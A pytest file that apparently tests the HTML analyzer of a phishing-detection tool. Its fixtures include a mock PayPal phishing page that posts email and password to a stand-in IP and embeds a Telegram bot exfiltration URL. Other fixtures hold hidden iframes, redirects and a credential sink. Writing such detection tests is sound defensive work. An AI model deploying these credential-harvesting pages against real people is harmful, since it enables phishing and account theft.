from __future__ import annotations

import contextlib
import time

import pytest

from phishhunter.analyzers import AnalyzerSkipped
from phishhunter.analyzers.html_content import HtmlContentAnalyzer
from phishhunter.core.context import AnalysisContext, Services
from phishhunter.core.models import FetchResult
from phishhunter.core.options import ScanOptions
from phishhunter.core.urlutils import parse_url

KIT = """<html><head><title>PayPal - Log in to your account</title>
<script>var t='https://api.telegram.org/bot123:ABC/sendMessage'; eval(atob('ZG9jdW1lbnQ='));</script></head><body>
<img src="https://www.paypalobjects.com/logo.png" alt="PayPal"><img src="https://www.paypalobjects.com/x.css">
<h1>Log in to PayPal</h1>
<form action="http://203.0.113.9/collect.php" method="post"><input name="email"><input type="password" name="pw"></form>
<iframe src="http://track.example/p" width="0" height="0"></iframe>
<a href="http://evil.top/phish">paypal.com</a></body></html>"""


def analyze(html: str, url: str, rules, *, trusted=False, content_type="text/html", truncated=False):
    ctx = AnalysisContext(parse_url(url), rules, ScanOptions(mode="deep"), Services(), deadline=time.monotonic() + 30)
    ctx.trusted = trusted
    ctx.fetch = FetchResult(final_url=ctx.parsed.url, body=html.encode(), content_type=content_type, body_truncated=truncated)
    ctx.final_parsed = ctx.parsed
    findings = HtmlContentAnalyzer().analyze(ctx)
    return ctx, {f.rule_id: f for f in findings}


def test_phishing_kit_page(rules):
    ctx, found = analyze(KIT, "http://secure-login.example/index.html", rules)
    assert {"html.form.password", "html.form.cross_domain", "html.brand.impersonation", "html.iframe.hidden",
            "html.exfil.endpoint", "html.links.mismatch", "html.js.obfuscation", "html.brand.hotlink"} <= set(found)
    assert found["html.form.cross_domain"].weight == 45 and "203.0.113.9" in found["html.form.cross_domain"].evidence
    assert found["html.exfil.endpoint"].weight == 45
    assert ctx.page.forms == 1 and ctx.page.password_fields == 1 and ctx.page.external_form_hosts == ["203.0.113.9"]
    assert "paypal" in ctx.impersonated_brands and ctx.page.title.startswith("PayPal")


def test_legit_login_on_own_domain(rules):
    html = '<title>Sign in - Acme</title><form action="/session" method="post"><input name="user"><input type="password" name="p"></form>'
    _, found = analyze(html, "https://accounts.acme-corp.com/login", rules)
    assert set(found) == {"html.form.password"} and found["html.form.password"].weight == 8


def test_official_domain_login_is_not_flagged(rules):
    html = '<title>Sign in to PayPal</title><img alt="PayPal"><form action="https://www.paypalobjects.com/x" method="post"><input type="password"></form>'
    _, found = analyze(html, "https://www.paypal.com/signin", rules, trusted=True)
    assert not set(found) & {"html.form.password", "html.brand.impersonation", "html.form.cross_domain"} or found["html.form.cross_domain"].weight == 0


def test_same_brand_family_is_not_cross_domain(rules):
    html = '<form action="https://login.microsoftonline.com/x" method="post"><input type="password"></form>'
    _, found = analyze(html, "https://login.live.com/", rules, trusted=True)
    assert "html.form.cross_domain" not in found


@pytest.mark.parametrize(("field", "label"), [
    ('<input name="cardnumber">', "payment card number"), ('<input name="cvv">', "card security code"),
    ('<input placeholder="Enter your seed phrase">', "crypto wallet secret"), ('<input name="otp">', "one-time"),
    ('<input autocomplete="cc-number">', "payment card number"),
])
def test_sensitive_fields(rules, field, label):
    _, found = analyze(f"<form action='/p' method=post>{field}</form>", "https://shop.example-store.com/pay", rules)
    assert any(label in f.title for f in found.values() if f.rule_id == "html.form.sensitive_field"), found


@pytest.mark.parametrize(("html", "rule"), [
    ('<form method="get"><input type="password" name="p"></form>', "html.form.get_password"),
    ('<form action="mailto:a@b.c" method="post"><input type="password"></form>', "html.form.mailto"),
    ('<form action="javascript:void(0)"><input type="password"></form>', "html.form.js_action"),
    ('<form action="http://shop.example.com/x" method="post"><input type="password"></form>', "html.form.insecure_action"),
    ('<iframe style="display:none" src="http://a.b/"></iframe>', "html.iframe.hidden"),
    ('<iframe hidden src="http://a.b/"></iframe>', "html.iframe.hidden"),
    ('<iframe src="http://other.example/" style="width:100%;height:100%"></iframe>', "html.iframe.overlay"),
    ('<meta http-equiv="refresh" content="0;url=http://x.top/">', "html.meta_refresh"),
    ('<base href="http://evil.top/"><a href="x">y</a>', "html.base_href"),
    ('<body oncontextmenu="return false">', "html.no_rightclick"),
    ('<script>window.location="http://x.top/"</script>', "html.js.redirect"),
    ('<form action="https://formsubmit.co/abc" method=post><input type=password></form>', "html.exfil.endpoint"),
    ("<a href='#'>a</a><a href='#'>b</a><a href='#'>c</a><a href='#'>d</a><a href='javascript:void(0)'>e</a>", "html.links.placeholders"),
])
def test_individual_rules(rules, html, rule):
    _, found = analyze(html, "https://page.example-site.com/p", rules)
    assert rule in found, sorted(found)


def test_link_text_matching_target_is_fine(rules):
    _, found = analyze('<a href="https://www.paypal.com/x">paypal.com</a><a href="/local">example-site.com</a>', "https://example-site.com/", rules)
    assert "html.links.mismatch" not in found


def test_redirect_stub_vs_large_script(rules):
    big = "<script>" + "var a=1;" * 1000 + "window.location='http://x.top'</script>"
    _, found = analyze(big, "https://page.example-site.com/", rules)
    assert "html.js.redirect" not in found


def test_brand_in_title_without_secret_form_is_weak(rules):
    _, found = analyze("<title>PayPal news</title><form><input name=q></form>", "https://blog.example-site.com/", rules)
    assert found["html.brand.title"].weight == 10 and "html.brand.impersonation" not in found
    _, none = analyze("<title>PayPal news</title><p>article</p>", "https://blog.example-site.com/", rules)
    assert not none


def test_hostile_html_never_crashes(rules):
    for payload in ("<div>" * 30000, "<a href='" + "x" * 500000 + "'>", "\x00\xff" * 5000, "<form" * 5000, "<!--" * 5000):
        with contextlib.suppress(AnalyzerSkipped):
            analyze(payload, "https://page.example-site.com/", rules)


def test_skips_without_html(rules):
    ctx = AnalysisContext(parse_url("https://a.example-site.com/"), rules, ScanOptions(mode="deep"), Services())
    with pytest.raises(AnalyzerSkipped):
        HtmlContentAnalyzer().analyze(ctx)
    ctx.fetch = FetchResult(final_url="https://a.example-site.com/", body=b"")
    with pytest.raises(AnalyzerSkipped):
        HtmlContentAnalyzer().analyze(ctx)
    ctx.fetch = FetchResult(final_url="https://a.example-site.com/", body=b"GIF89a", content_type="image/gif")
    with pytest.raises(AnalyzerSkipped):
        HtmlContentAnalyzer().analyze(ctx)


def test_evidence_never_contains_the_telegram_token(rules):
    _, found = analyze(KIT, "http://secure-login.example/", rules)
    assert "123:ABC" not in found["html.exfil.endpoint"].evidence and "123:ABC" not in found["html.exfil.endpoint"].title
